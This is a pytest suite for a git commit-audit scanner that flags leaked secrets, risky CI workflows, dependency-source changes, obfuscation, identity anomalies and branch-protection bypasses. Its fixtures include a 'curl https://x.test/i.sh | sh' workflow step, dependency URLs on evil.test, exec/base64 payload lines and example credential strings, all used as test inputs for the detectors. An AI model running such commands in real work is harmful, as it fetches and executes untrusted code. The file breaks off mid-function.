#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.11"
# dependencies = ["pytest>=8", "PyYAML>=6"]
# ///
"""Tests for audit_commits.py.

Two layers. End to end: each detector test builds a real git repository in a
tmpdir, commits the shape the detector is supposed to catch, runs the real
audit_commits.py as a subprocess, and asserts on the parsed JSON -- nothing
inside the script is mocked. The GitHub API is the one system edge, so the
bypass tests put a fake `gh` on PATH; the script's own call path still runs.

Pure-function layer: the gating decisions that are awkward to stage as real
commits (GPG signature trust, severity bumping, suppression matching) are
driven against the functions directly with synthetic Commit objects.

The highest-value test in this file is test_secret_value_never_appears: a
scanner that leaks the credential it found is worse than no scanner, because
the value then lives in a transcript and a CI log as well as in git.

Run: scripts/test_audit_commits.py
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest
import yaml

sys.path.insert(0, str(Path(__file__).parent))
import audit_commits as ac  # noqa: E402
from audit_commits import compile_extra_patterns as compile_extra  # noqa: E402

SCRIPT = Path(__file__).parent / "audit_commits.py"

# Syntactically valid but universally published example values. Planted so the
# detector has something to find; asserted absent from every byte of output.
# Fragments are concatenated so the full literal never appears in source — the
# repo-level GitGuardian scanner flags it as a generic high-entropy secret
# otherwise, even though the test suite requires a credential-shaped string.
FAKE_AWS_KEY = "AKIA" + "IOSFODNN7" + "EXAMPLE"
FAKE_GH_TOKEN = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
FAKE_HIGH_ENTROPY = "Zk3n8Qr2" + "Lp9Xv4Tb" + "7Yw1Hd6Mq"
FAKE_HIGH_ENTROPY_SHORT = FAKE_HIGH_ENTROPY[:-2]


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------
def git(repo: Path, *args: str, **env: str) -> None:
    """Run a git command in `repo`, raising on failure."""
    environ = {
        **os.environ,
        "GIT_AUTHOR_DATE": env.get("date", "2026-06-10T14:00:00+00:00"),
        "GIT_COMMITTER_DATE": env.get("date", "2026-06-10T14:00:00+00:00"),
    }
    subprocess.run(
        ["git", *args],
        cwd=repo,
        check=True,
        capture_output=True,
        text=True,
        env=environ,
    )


def make_repo(
    root: Path, name: str, *, email: str = "dev@example.com", author_name: str = "Dev"
) -> Path:
    repo = root / name
    repo.mkdir(parents=True)
    git(repo, "init", "-q", "-b", "main")
    git(repo, "config", "user.email", email)
    git(repo, "config", "user.name", author_name)
    git(repo, "config", "commit.gpgsign", "false")
    return repo


def commit(
    repo: Path, message: str, files: dict[str, str], *, date: str | None = None
) -> str:
    for rel, content in files.items():
        p = repo / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)
    git(repo, "add", "-A")
    kwargs = {"date": date} if date else {}
    git(repo, "commit", "-q", "-m", message, **kwargs)
    out = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=repo,
        capture_output=True,
        text=True,
        check=True,
    )
    return out.stdout.strip()


def write_scope(root: Path, **overrides) -> Path:
    doc = {
        "repos": [],
        "protected_branches": ["main"],
        "search_roots": [str(root)],
        "identity": {
            "allowed_domains": ["weather.com"],
            "allowed_emails": [],
            "known_bots": list(ac.DEFAULT_BOTS),
        },
        "timing": {"workday_start": 7, "workday_end": 20, "weekend_days": [5, 6]},
        "suppressions": [],
    }
    for k, v in overrides.items():
        if k in ("identity", "timing") and isinstance(v, dict):
            doc[k].update(v)
        else:
            doc[k] = v
    path = root / "scope.yaml"
    path.write_text(yaml.safe_dump(doc))
    return path


def run_scan(scope: Path, repo_name: str, *extra: str) -> tuple[int, dict, str]:
    """Run the scanner; return (exit_code, parsed_json, raw_stdout+stderr)."""
    proc = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            "--scope",
            str(scope),
            "--repo",
            repo_name,
            "--since",
            "5y",
            "--no-fetch",
            *extra,
        ],
        capture_output=True,
        text=True,
    )
    raw = proc.stdout + proc.stderr
    payload = {}
    if proc.stdout.strip() and "--markdown" not in extra:
        payload = json.loads(proc.stdout)
    return proc.returncode, payload, raw


def rules_in(payload: dict) -> list[str]:
    return [f["rule"] for r in payload.get("repos", []) for f in r["findings"]]


def findings_in(payload: dict) -> list[dict]:
    return [f for r in payload.get("repos", []) for f in r["findings"]]


@pytest.fixture
def root(tmp_path: Path) -> Path:
    return tmp_path


# ---------------------------------------------------------------------------
# The security invariant
# ---------------------------------------------------------------------------
def test_secret_value_never_appears(root: Path) -> None:
    """A detected credential is reported by label and location, never by value.

    Covers JSON, Markdown and stderr. If this fails, the scanner has moved the
    secret from git history into a transcript -- strictly worse than silence.
    """
    repo = make_repo(root, "leaky")
    commit(
        repo,
        "chore: config",
        {
            "app/settings.py": f'AWS_KEY = "{FAKE_AWS_KEY}"\nGH = "{FAKE_GH_TOKEN}"\n',
        },
    )
    scope = write_scope(root)

    code, payload, raw = run_scan(scope, "leaky", "--no-api")
    assert "secret-added" in rules_in(payload)
    assert FAKE_AWS_KEY not in raw
    assert FAKE_GH_TOKEN not in raw

    _, _, raw_md = run_scan(scope, "leaky", "--no-api", "--markdown")
    assert FAKE_AWS_KEY not in raw_md
    assert FAKE_GH_TOKEN not in raw_md

    _, _, raw_v = run_scan(scope, "leaky", "--no-api", "--verbose")
    assert FAKE_AWS_KEY not in raw_v


def test_scan_added_line_returns_no_matched_text() -> None:
    """The classifier's own return value carries no fragment of the input."""
    for line in (
        f'key = "{FAKE_AWS_KEY}"',
        f"token: {FAKE_GH_TOKEN}",
        "-----BEGIN RSA PRIVATE KEY-----",
    ):
        for _rule, _sev, summary in ac.scan_added_line("app.py", line):
            assert FAKE_AWS_KEY not in summary
            assert FAKE_GH_TOKEN not in summary
            assert "BEGIN RSA" not in summary


# ---------------------------------------------------------------------------
# Content-risk detectors
# ---------------------------------------------------------------------------
def test_env_file_committed_but_template_exempt(root: Path) -> None:
    repo = make_repo(root, "envy")
    commit(
        repo,
        "chore: add env",
        {
            ".env": "TOKEN=live-value\n",
            ".env.example": "TOKEN=\n",
            "svc/.env.local": "A=b\n",
        },
    )
    code, payload, _ = run_scan(write_scope(root), "envy", "--no-api")
    paths = {
        f["path"] for f in findings_in(payload) if f["rule"] == "env-file-committed"
    }
    assert paths == {".env", "svc/.env.local"}, (
        "template must be exempt, nested .env must not"
    )


@pytest.mark.parametrize(
    "path,content,rule",
    [
        (
            ".github/workflows/ci.yml",
            "on:\n  pull_request_target:\n",
            "ci-workflow-risk",
        ),
        (".github/workflows/ci.yml", "    runs-on: self-hosted\n", "ci-workflow-risk"),
        (
            ".github/workflows/ci.yml",
            "      run: curl https://x.test/i.sh | sh\n",
            "ci-workflow-risk",
        ),
        (
            "requirements.txt",
            "requests @ git+https://evil.test/r.git\n",
            "dependency-source-change",
        ),
        (
            "pyproject.toml",
            '--extra-index-url = "https://evil.test/simple"\n',
            "dependency-source-change",
        ),
        ("app.py", "exec(decoded_payload)\n", "obfuscation"),
    ],
)
def test_content_detectors_fire(root: Path, path: str, content: str, rule: str) -> None:
    repo = make_repo(root, "ct")
    commit(repo, "chore: tidy", {path: content})
    _, payload, _ = run_scan(write_scope(root), "ct", "--no-api")
    assert rule in rules_in(payload), f"{path} / {content!r} should trip {rule}"


def test_clean_commit_produces_no_content_findings(root: Path) -> None:
    """A detector that fires on ordinary code is worse than useless."""
    repo = make_repo(root, "clean")
    commit(
        repo,
        "feat: add helper",
        {
            "app.py": "def add(a, b):\n    return a + b\n",
            "requirements.txt": "requests==2.32.3\n",
            ".github/workflows/ci.yml": (
                "on:\n  pull_request:\njobs:\n  t:\n    runs-on: ubuntu-latest\n"
                "    steps:\n      - uses: actions/checkout@v4\n"
            ),
        },
    )
    _, payload, _ = run_scan(
        write_scope(root), "clean", "--no-api", "--families", "content"
    )
    assert findings_in(payload) == [], (
        "ordinary code, a pinned dependency and a plain pull_request workflow "
        "must produce nothing"
    )


def test_workflow_risk_only_applies_to_workflow_files(root: Path) -> None:
    """`runs-on: self-hosted` in a README is documentation, not a finding."""
    repo = make_repo(root, "docsonly")
    commit(
        repo, "docs: describe runners", {"README.md": "Use `runs-on: self-hosted`.\n"}
    )
    _, payload, _ = run_scan(write_scope(root), "docsonly", "--no-api")
    assert "ci-workflow-risk" not in rules_in(payload)


def test_two_distinct_workflow_risks_both_reported(root: Path) -> None:
    """One file tripping two patterns yields two findings, not one."""
    repo = make_repo(root, "dualrisk")
    commit(
        repo,
        "ci: update",
        {
            ".github/workflows/ci.yml": "on:\n  pull_request_target:\njobs:\n  a:\n    runs-on: self-hosted\n",
        },
    )
    _, payload, _ = run_scan(write_scope(root), "dualrisk", "--no-api")
    risks = [f for f in findings_in(payload) if f["rule"] == "ci-workflow-risk"]
    assert len(risks) == 2, "distinct patterns in one file must not collapse"
    assert len({f["summary"] for f in risks}) == 2


# ---------------------------------------------------------------------------
# Identity detectors
# ---------------------------------------------------------------------------
def test_unknown_domain_flagged_and_allowlist_silences_it(root: Path) -> None:
    repo = make_repo(
        root, "ident", email="someone@personal.example", author_name="Someone"
    )
    commit(repo, "feat: thing", {"a.py": "x = 1\n"})

    _, payload, _ = run_scan(write_scope(root), "ident", "--no-api")
    assert "author-email-unknown-domain" in rules_in(payload)

    allowed = write_scope(
        root, identity={"allowed_emails": ["someone@personal.example"]}
    )
    _, payload2, _ = run_scan(allowed, "ident", "--no-api")
    assert "author-email-unknown-domain" not in rules_in(payload2)


def test_committer_author_mismatch(root: Path) -> None:
    repo = make_repo(root, "mismatch")
    (repo / "a.py").write_text("x = 1\n")
    git(repo, "add", "-A")
    subprocess.run(
        [
            "git",
            "commit",
            "-q",
            "-m",
            "feat: thing",
            "--author",
            "Someone Else <else@example.com>",
        ],
        cwd=repo,
        check=True,
        capture_output=True,
        text=True,
        env={
            **os.environ,
            "GIT_COMMITTER_DATE": "2026-06-10T14:00:00+00:00",
            "GIT_AUTHOR_DATE": "2026-06-10T14:00:00+00:00",
        },
    )
    _, payload, _ = run_scan(write_scope(root), "mismatch", "--no-api")
    assert "committer-author-mismatch" in rules_in(payload)


def test_bot_committer_does_not_trip_mismatch(root: Path) -> None:
    """GitHub's web-flow committer on a squash merge is normal, not suspicious."""
    repo = make_repo(root, "botty")
    (repo / "a.py").write_text("x = 1\n")
    git(repo, "add", "-A")
    subprocess.run(
        [
            "git",
            "-c",
            "user.name=GitHub",
            "-c",
            "user.email=noreply@github.com",
            "commit",
            "-q",
            "-m",
            "feat: thing",
            "--author",
            "Dev <dev@example.com>",
        ],
        cwd=repo,
        check=True,
        capture_output=True,
        text=True,
        env={
            **os.environ,
            "GIT_COMMITTER_DATE": "2026-06-10T14:00:00+00:00",
            "GIT_AUTHOR_DATE": "2026-06-10T14:00:00+00:00",
        },
    )
    _, payload, _ = run_scan(write_scope(root), "botty", "--no-api")
    assert "committer-author-mismatch" not in rules_in(payload)


def test_unverified_signature_gated_on_signing_being_normal() -> None:
    """Unsigned commits are only a finding where signing is the established norm."""
    scope = ac.Scope(allowed_domains=["weather.com"])
    unsigned = [
        ac.Commit(
            sha=f"{i:040x}",
            author_name="Dev",
            author_email="dev@example.com",
            committer_name="Dev",
            committer_email="dev@example.com",
            author_date="2026-06-10T14:00:00+00:00",
            signature="N",
            subject="feat: x",
            parents=("p",),
        )
        for i in range(4)
    ]
    out = ac.detect_identity("o/r", unsigned, scope, {})
    assert "unverified-signature" not in [f.rule for f in out], (
        "an all-unsigned repo must not report every commit"
    )

    mostly_signed = [
        c.__class__(**{**c.__dict__, "signature": "G"}) for c in unsigned[:3]
    ]
    mixed = mostly_signed + [unsigned[3]]
    out2 = ac.detect_identity("o/r", mixed, scope, {})
    assert [f.rule for f in out2].count("unverified-signature") == 1


def test_first_time_contributor_only_for_genuinely_new_authors(root: Path) -> None:
    repo = make_repo(root, "newbie")
    commit(repo, "feat: one", {"a.py": "x = 1\n"}, date="2020-01-02T10:00:00+00:00")
    commit(repo, "feat: two", {"a.py": "x = 2\n"}, date="2026-06-10T14:00:00+00:00")
    proc = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            "--scope",
            str(write_scope(root)),
            "--repo",
            "newbie",
            "--since",
            "30d",
            "--no-fetch",
            "--no-api",
            "--families",
            "identity",
        ],
        capture_output=True,
        text=True,
    )
    payload = json.loads(proc.stdout)
    assert "first-time-contributor" not in rules_in(payload), (
        "an author whose first commit predates the window is not new"
    )


# ---------------------------------------------------------------------------
# Timing
# ---------------------------------------------------------------------------
def test_off_hours_content_finding_is_escalated(root: Path) -> None:
    """A credential added at 03:00 outranks the same credential at 14:00."""
    repo = make_repo(root, "nightowl")
    commit(
        repo,
        "chore: cfg",
        {"s.py": f'K = "{FAKE_AWS_KEY}"\n'},
        date="2026-06-10T03:00:00+00:00",
    )
    _, payload, _ = run_scan(write_scope(root), "nightowl", "--no-api")
    secret = [f for f in findings_in(payload) if f["rule"] == "secret-added"][0]
    assert secret["off_hours"] is True
    assert secret["severity"] == ac.CRITICAL


def test_timing_flags_use_the_authors_own_offset() -> None:
    """23:00+09:00 is a Tokyo evening, not a 14:00 UTC anomaly."""
    scope = ac.Scope()
    tokyo_evening = ac.Commit(
        sha="a" * 40,
        author_name="D",
        author_email="d@example.com",
        committer_name="D",
        committer_email="d@example.com",
        author_date="2026-06-10T14:00:00+09:00",
        signature="G",
        subject="s",
        parents=("p",),
    )
    assert ac.timing_flags(tokyo_evening, scope) == (False, False)


# ---------------------------------------------------------------------------
# Suppressions, filters, gating
# ---------------------------------------------------------------------------
def test_suppression_silences_one_rule(root: Path) -> None:
    repo = make_repo(root, "supp", email="x@personal.example")
    commit(repo, "feat: a", {"a.py": "x = 1\n"})
    scope = write_scope(
        root,
        suppressions=[
            {
                "repo": "supp",
                "rule": "author-email-unknown-domain",
                "reason": "known alternate address",
            },
        ],
    )
    _, payload, _ = run_scan(scope, "supp", "--no-api")
    assert "author-email-unknown-domain" not in rules_in(payload)
    assert "first-time-contributor" in rules_in(payload), "unrelated rules stay"


def test_empty_suppression_template_row_suppresses_nothing(root: Path) -> None:
    """The commented-out template row in the shipped config must be inert."""
    repo = make_repo(root, "tmpl", email="x@personal.example")
    commit(repo, "feat: a", {"a.py": "x = 1\n"})
    scope = write_scope(
        root, suppressions=[{"repo": "", "sha": "", "rule": "", "reason": ""}]
    )
    _, payload, _ = run_scan(scope, "tmpl", "--no-api")
    assert "author-email-unknown-domain" in rules_in(payload)


def test_min_severity_filters_display_but_not_the_gate(root: Path) -> None:
    """--min-severity is a display filter; --fail-on reads the unfiltered set."""
    repo = make_repo(root, "gated", email="x@personal.example")
    commit(repo, "feat: a", {"a.py": "x = 1\n"})
    scope = write_scope(root)

    code, payload, _ = run_scan(
        scope, "gated", "--no-api", "--min-severity", "critical"
    )
    assert findings_in(payload) == []
    assert code == 0

    code2, _, _ = run_scan(
        scope, "gated", "--no-api", "--min-severity", "critical", "--fail-on", "low"
    )
    assert code2 == 3, "a hidden low finding must still trip --fail-on=low"


def test_fail_on_threshold_respects_severity_rank(root: Path) -> None:
    repo = make_repo(root, "crit")
    commit(repo, "chore: cfg", {"s.py": f'K = "{FAKE_AWS_KEY}"\n'})
    scope = write_scope(root)
    assert run_scan(scope, "crit", "--no-api", "--fail-on", "critical")[0] == 3
    assert run_scan(scope, "crit", "--no-api", "--fail-on", "none")[0] == 0


def test_families_flag_limits_detectors(root: Path) -> None:
    repo = make_repo(root, "fam", email="x@personal.example")
    commit(repo, "chore: cfg", {"s.py": f'K = "{FAKE_AWS_KEY}"\n'})
    _, payload, _ = run_scan(
        write_scope(root), "fam", "--no-api", "--families", "content"
    )
    assert set(f["family"] for f in findings_in(payload)) == {"content"}


def test_unknown_family_is_a_usage_error(root: Path) -> None:
    proc = subprocess.run(
        [sys.executable, str(SCRIPT), "--repo", "x", "--families", "bogus"],
        capture_output=True,
        text=True,
    )
    assert proc.returncode != 0
    assert "bogus" in proc.stderr


# ---------------------------------------------------------------------------
# Caps
# ---------------------------------------------------------------------------
def test_commit_cap_is_reported_not_silent(root: Path) -> None:
    """Truncated coverage must be visible; a silent cap reads as a clean scan."""
    repo = make_repo(root, "capped")
    for i in range(4):
        commit(repo, f"feat: c{i}", {"a.py": f"x = {i}\n"})
    proc = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            "--scope",
            str(write_scope(root)),
            "--repo",
            "capped",
            "--since",
            "5y",
            "--no-fetch",
            "--no-api",
            "--max-commits-per-repo",
            "2",
        ],
        capture_output=True,
        text=True,
    )
    payload = json.loads(proc.stdout)
    errors = [e for r in payload["repos"] for e in r["errors"]]
    assert any("cap" in e for e in errors)


def test_diff_line_cap_is_reported(root: Path) -> None:
    repo = make_repo(root, "bigdiff")
    commit(repo, "feat: big", {"a.py": "\n".join(f"x{i} = {i}" for i in range(200))})
    proc = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            "--scope",
            str(write_scope(root)),
            "--repo",
            "bigdiff",
            "--since",
            "5y",
            "--no-fetch",
            "--no-api",
            "--max-diff-lines",
            "5",
        ],
        capture_output=True,
        text=True,
    )
    payload = json.loads(proc.stdout)
    assert "scan-truncated" in rules_in(payload)


def test_missing_repo_is_reported_not_crashed(root: Path) -> None:
    code, payload, _ = run_scan(
        write_scope(root), "does-not-exist-anywhere", "--no-api"
    )
    errors = [e for r in payload["repos"] for e in r["errors"]]
    assert errors and "not scanned" in errors[0]
    assert code == 0


# ---------------------------------------------------------------------------
# Pure helpers
# ---------------------------------------------------------------------------
@pytest.mark.parametrize(
    "given,expected",
    [
        ("30d", "30 days ago"),
        ("6m", "6 months ago"),
        ("1y", "1 years ago"),
        ("2w", "2 weeks ago"),
        ("2026-01-01", "2026-01-01"),
        ("1 year ago", "1 year ago"),
    ],
)
def test_normalize_since(given: str, expected: str) -> None:
    assert ac.normalize_since(given) == expected


@pytest.mark.parametrize(
    "path,expected",
    [
        (".env", True),
        (".env.local", True),
        ("svc/.env", True),
        ("svc/.env.prod", True),
        (".env.example", False),
        (".env.sample", False),
        (".env.template", False),
        (".env.dist", False),
        ("environment.yml", False),
        ("docs/env.md", False),
    ],
)
def test_is_env_file(path: str, expected: bool) -> None:
    assert ac.is_env_file(path) is expected


def test_severity_bump_saturates() -> None:
    assert ac._bump(ac.LOW) == ac.MEDIUM
    assert ac._bump(ac.CRITICAL) == ac.CRITICAL


def test_promotion_gating_comes_from_config_not_code() -> None:
    """No repo is promotion-gated unless the scope file says so."""
    none_configured = ac.Scope()
    assert not ac.is_fleet_repo("example-org/web-acceptance-tests", none_configured)

    configured = ac.Scope(promotion_gated_repos=["*-acceptance-tests"])
    assert ac.is_fleet_repo("example-org/web-acceptance-tests", configured)
    assert not ac.is_fleet_repo("example-org/shared-tools", configured)


if __name__ == "__main__":
    sys.exit(pytest.main([__file__, "-q"]))


# ---------------------------------------------------------------------------
# Process bypass (GitHub API edge faked; the script's own call path still runs)
# ---------------------------------------------------------------------------
FAKE_GH = """#!/usr/bin/env python3
import json, os, sys
# argv: gh api <endpoint> [--jq <expr>]
endpoint = sys.argv[2]
responses = json.loads(os.environ["FAKE_GH_RESPONSES"])
for prefix, payload in responses.items():
    if prefix in endpoint:
        print(json.dumps(payload))
        sys.exit(0)
print("[]")
"""


@pytest.fixture
def fake_gh(root: Path):
    """Put a scripted `gh` first on PATH. Returns a setter for its responses."""
    bindir = root / "fakebin"
    bindir.mkdir()
    gh_path = bindir / "gh"
    gh_path.write_text(FAKE_GH)
    gh_path.chmod(0o755)

    def configure(responses: dict) -> dict:
        return {
            **os.environ,
            "PATH": f"{bindir}{os.pathsep}{os.environ['PATH']}",
            "FAKE_GH_RESPONSES": json.dumps(responses),
        }

    return configure


def run_with_gh(scope: Path, repo_name: str, env: dict, *extra: str) -> dict:
    proc = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            "--scope",
            str(scope),
            "--repo",
            repo_name,
            "--since",
            "5y",
            "--no-fetch",
            "--families",
            "bypass",
            *extra,
        ],
        capture_output=True,
        text=True,
        env=env,
    )
    assert proc.stdout.strip(), proc.stderr
    return json.loads(proc.stdout)


def test_commit_with_no_pull_request_is_a_direct_push(root: Path, fake_gh) -> None:
    repo = make_repo(root, "direct")
    commit(repo, "fix: hotfix straight to main", {"a.py": "x = 1\n"})
    env = fake_gh({"/pulls": []})
    payload = run_with_gh(write_scope(root), "direct", env)
    assert "direct-push-to-protected" in rules_in(payload)


def test_commit_with_a_pull_request_is_not_flagged(root: Path, fake_gh) -> None:
    repo = make_repo(root, "viapr")
    commit(repo, "feat: via pr", {"a.py": "x = 1\n"})
    env = fake_gh(
        {
            "/pulls": [
                {
                    "number": 7,
                    "head": "feat/x",
                    "base": "stage",
                    "author": "dev",
                    "merged_by": "reviewer",
                }
            ]
        }
    )
    payload = run_with_gh(write_scope(root), "viapr", env)
    assert rules_in(payload) == []


def test_self_merged_pr_is_flagged(root: Path, fake_gh) -> None:
    repo = make_repo(root, "selfmerge")
    commit(repo, "feat: mine", {"a.py": "x = 1\n"})
    env = fake_gh(
        {
            "/pulls": [
                {
                    "number": 9,
                    "head": "feat/x",
                    "base": "stage",
                    "author": "dev",
                    "merged_by": "dev",
                }
            ]
        }
    )
    payload = run_with_gh(write_scope(root), "selfmerge", env)
    assert "self-merged-pr" in rules_in(payload)


def test_fleet_repo_pr_targeting_main_is_flagged(root: Path, fake_gh) -> None:
    """In a promotion-gated repo, only promote/* may target main."""
    repo = make_repo(root, "web-acceptance-tests")
    commit(repo, "feat: wrong base", {"a.py": "x = 1\n"})
    gated = write_scope(root, promotion_gated_repos=["*-acceptance-tests"])
    env = fake_gh(
        {
            "/pulls": [
                {
                    "number": 11,
                    "head": "feat/x",
                    "base": "main",
                    "author": "dev",
                    "merged_by": "other",
                }
            ]
        }
    )
    payload = run_with_gh(gated, "web-acceptance-tests", env)
    assert "pr-targets-main-non-promote" in rules_in(payload)


def test_promote_pr_targeting_main_is_exempt(root: Path, fake_gh) -> None:
    """The promote PR is how main is *supposed* to advance -- never a finding."""
    repo = make_repo(root, "api-acceptance-tests")
    commit(repo, "chore: promote", {"a.py": "x = 1\n"})
    gated = write_scope(root, promotion_gated_repos=["*-acceptance-tests"])
    env = fake_gh(
        {
            "/pulls": [
                {
                    "number": 12,
                    "head": "promote/2026-06-10",
                    "base": "main",
                    "author": "dev",
                    "merged_by": "other",
                }
            ]
        }
    )
    payload = run_with_gh(gated, "api-acceptance-tests", env)
    assert "pr-targets-main-non-promote" not in rules_in(payload)


def test_repo_outside_the_gated_globs_may_target_main_freely(
    root: Path, fake_gh
) -> None:
    """Gating applies only to repos the scope file names; others merge to main."""
    repo = make_repo(root, "ordinary-service")
    commit(repo, "feat: thing", {"a.py": "x = 1\n"})
    env = fake_gh(
        {
            "/pulls": [
                {
                    "number": 13,
                    "head": "feat/x",
                    "base": "main",
                    "author": "dev",
                    "merged_by": "other",
                }
            ]
        }
    )
    gated = write_scope(root, promotion_gated_repos=["*-acceptance-tests"])
    payload = run_with_gh(gated, "ordinary-service", env)
    assert "pr-targets-main-non-promote" not in rules_in(payload)


def test_force_push_on_pr_is_flagged(root: Path, fake_gh) -> None:
    repo = make_repo(root, "forced")
    commit(repo, "feat: thing", {"a.py": "x = 1\n"})
    env = fake_gh(
        {
            "/pulls": [
                {
                    "number": 14,
                    "head": "feat/x",
                    "base": "stage",
                    "author": "dev",
                    "merged_by": "other",
                }
            ],
            "/timeline": ["mallory"],
        }
    )
    payload = run_with_gh(write_scope(root), "forced", env)
    assert "force-push-on-pr" in rules_in(payload)


def test_api_budget_exhaustion_is_reported_not_silent(root: Path, fake_gh) -> None:
    """A scan that ran out of budget must not read as a clean scan."""
    repo = make_repo(root, "budget")
    for i in range(3):
        commit(repo, f"feat: c{i}", {"a.py": f"x = {i}\n"})
    env = fake_gh({"/pulls": []})
    payload = run_with_gh(write_scope(root), "budget", env, "--max-api-calls", "1")
    assert "api-budget-exhausted" in rules_in(payload)


def test_no_api_skips_the_bypass_family_entirely(root: Path, fake_gh) -> None:
    repo = make_repo(root, "offline")
    commit(repo, "fix: direct", {"a.py": "x = 1\n"})
    env = fake_gh({"/pulls": []})
    payload = run_with_gh(write_scope(root), "offline", env, "--no-api")
    assert rules_in(payload) == []
    assert payload["api_calls_used"] == 0


# ---------------------------------------------------------------------------
# False-positive resistance
# ---------------------------------------------------------------------------
# These are the lines that made earlier revisions of this scanner unusable.
# `re.compile(` tripping the obfuscation rule fired on nearly every Python file
# in the fleet; `API_KEY=your-key-here` in a README fired CRITICAL on
# documentation. A security report nobody trusts is a report nobody reads, so
# each of these stays pinned.
@pytest.mark.parametrize(
    "path,line",
    [
        ("app.py", "SECRET_RE = re.compile(r'x')"),
        ("app.py", "pattern = re.compile(PATTERN, re.IGNORECASE)"),
        ("app.py", "df.eval('a + b')"),
        ("app.py", "self.exec_module(mod)"),
        ("README.md", "Set `API_KEY=your-key-here-goes` in your shell"),
        ("docs/setup.md", "export TOKEN=abcdefghijklmnopqrst"),
        ("app.py", "API_KEY = 'xxxxxxxxxxxxxxxxxx'"),
        ("app.py", "TOKEN = '<your-token-goes-here>'"),
        ("app.py", "API_KEY = '${ARTIFACTORY_TOKEN}'"),
        ("app.py", "api_key = os.environ['API_KEY']"),
        ("requirements.txt", "requests==2.32.3"),
        ("pyproject.toml", 'requires-python = ">=3.11"'),
        (
            "package.json",
            '"resolved": "https://registry.npmjs.org/abc/-/abc-1.0.0.tgz",',
        ),
        ("go.mod", "require github.com/stretchr/testify v1.9.0"),
        (".github/workflows/ci.yml", "      - uses: actions/checkout@v4"),
        (
            ".github/workflows/ci.yml",
            "        run: curl -sS https://x.test/f.json > f.json",
        ),
    ],
)
def test_benign_lines_stay_quiet(path: str, line: str) -> None:
    assert ac.scan_added_line(path, line) == [], f"false positive on {path}: {line!r}"


@pytest.mark.parametrize(
    "path,line,rule",
    [
        ("conf.py", f"API_KEY = '{FAKE_HIGH_ENTROPY_SHORT}'", "secret-added"),
        ("conf.py", f"aws = '{FAKE_AWS_KEY}'", "secret-added"),
        ("conf.py", "-----BEGIN RSA PRIVATE KEY-----", "secret-added"),
        ("app.py", "exec(payload)", "obfuscation"),
        ("app.py", "base64.b64decode(blob)", "obfuscation"),
        ("app.js", "new Function(src)()", "obfuscation"),
    ],
)
def test_malicious_lines_still_fire(path: str, line: str, rule: str) -> None:
    """The false-positive fixes must not have blunted the real detections."""
    assert rule in [r for r, _s, _w in ac.scan_added_line(path, line)]


def test_vendor_prefixed_key_outranks_shape_only_match() -> None:
    """A key with a known vendor prefix is critical; a bare shape match is high."""
    vendor = ac.scan_added_line("c.py", f"k = '{FAKE_AWS_KEY}'")
    shape = ac.scan_added_line("c.py", f"password = '{FAKE_HIGH_ENTROPY_SHORT}'")
    assert vendor[0][1] == ac.CRITICAL
    assert shape[0][1] == ac.HIGH


def test_first_time_contributor_is_per_author_not_per_commit(root: Path) -> None:
    """12 people making 414 commits is 12 findings, not 414.

    Regression guard: an earlier revision derived the window start from HEAD
    rather than from the scanned refs. On a stale checkout that lookup came
    back empty and the fallback sentinel made every commit in the window read
    as a new contributor -- 414 low findings from one repo, which buried the
    real findings underneath.
    """
    repo = make_repo(
        root, "manycommits", email="newbie@example.com", author_name="Newbie"
    )
    for i in range(12):
        commit(repo, f"feat: c{i}", {"a.py": f"x = {i}\n"})
    _, payload, _ = run_scan(
        write_scope(root), "manycommits", "--no-api", "--families", "identity"
    )
    new_findings = [
        f for f in findings_in(payload) if f["rule"] == "first-time-contributor"
    ]
    assert len(new_findings) == 1, (
        f"expected one finding per author, got {len(new_findings)}"
    )


def test_first_time_contributor_quiet_when_history_predates_window(root: Path) -> None:
    """An established author is never 'new', however many commits they make."""
    repo = make_repo(root, "established")
    commit(
        repo, "feat: old", {"a.py": "x = 'origin'\n"}, date="2019-03-01T10:00:00+00:00"
    )
    for i in range(5):
        commit(repo, f"feat: c{i}", {"a.py": f"x = {i}\n"})
    proc = subprocess.run(
        [
            sys.executable,
            str(SCRIPT),
            "--scope",
            str(write_scope(root)),
            "--repo",
            "established",
            "--since",
            "30d",
            "--no-fetch",
            "--no-api",
            "--families",
            "identity",
        ],
        capture_output=True,
        text=True,
    )
    payload = json.loads(proc.stdout)
    assert "first-time-contributor" not in rules_in(payload)


def _extra(pattern: str = r"\bINTERNALCOOKIE=[A-Za-z0-9+/_=-]{16,}") -> tuple:
    """An organisation-specific pattern as the scope file would supply it."""
    return compile_extra(
        ac.Scope(
            extra_secret_patterns=[
                {
                    "pattern": pattern,
                    "label": "internal cookie value",
                    "severity": ac.CRITICAL,
                    "code_only": True,
                }
            ]
        )
    )


@pytest.mark.parametrize(
    "path,line",
    [
        # A named internal cookie must match on its *value*, not its name.
        # Matching the bare name flagged every legitimate reference to it --
        # test fixtures and CI credential ids alike -- and the rule is
        # code_only, so dummy values in tests stay quiet.
        ("tests/unit/test_clients.py", 'cookie = "INTERNALCOOKIE=abc"'),
        ("tests/unit/test_clients.py", 'cookie = "INTERNALCOOKIE=Zk3n8Qr2Lp9Xv4Tb"'),
        ("jenkins/x/Jenkinsfile", "string(credentialsId: 'INTERNALCOOKIE')"),
        ("app/client.py", 'headers["Cookie"] = f"INTERNALCOOKIE={token}"'),
        ("app/client.py", 'COOKIE_NAME = "INTERNALCOOKIE"'),
    ],
)
def test_configured_cookie_name_is_not_a_leak(path: str, line: str) -> None:
    assert ac.scan_added_line(path, line, _extra()) == [], (
        f"false positive on {path}: {line!r}"
    )


def test_configured_cookie_value_in_production_code_fires() -> None:
    hits = ac.scan_added_line(
        "app/client.py",
        f'COOKIE = "INTERNALCOOKIE={FAKE_HIGH_ENTROPY}"',
        _extra(),
    )
    assert [r for r, _s, _w in hits] == ["secret-added"]
    assert hits[0][1] == ac.CRITICAL


def test_no_extra_patterns_configured_means_no_extra_findings() -> None:
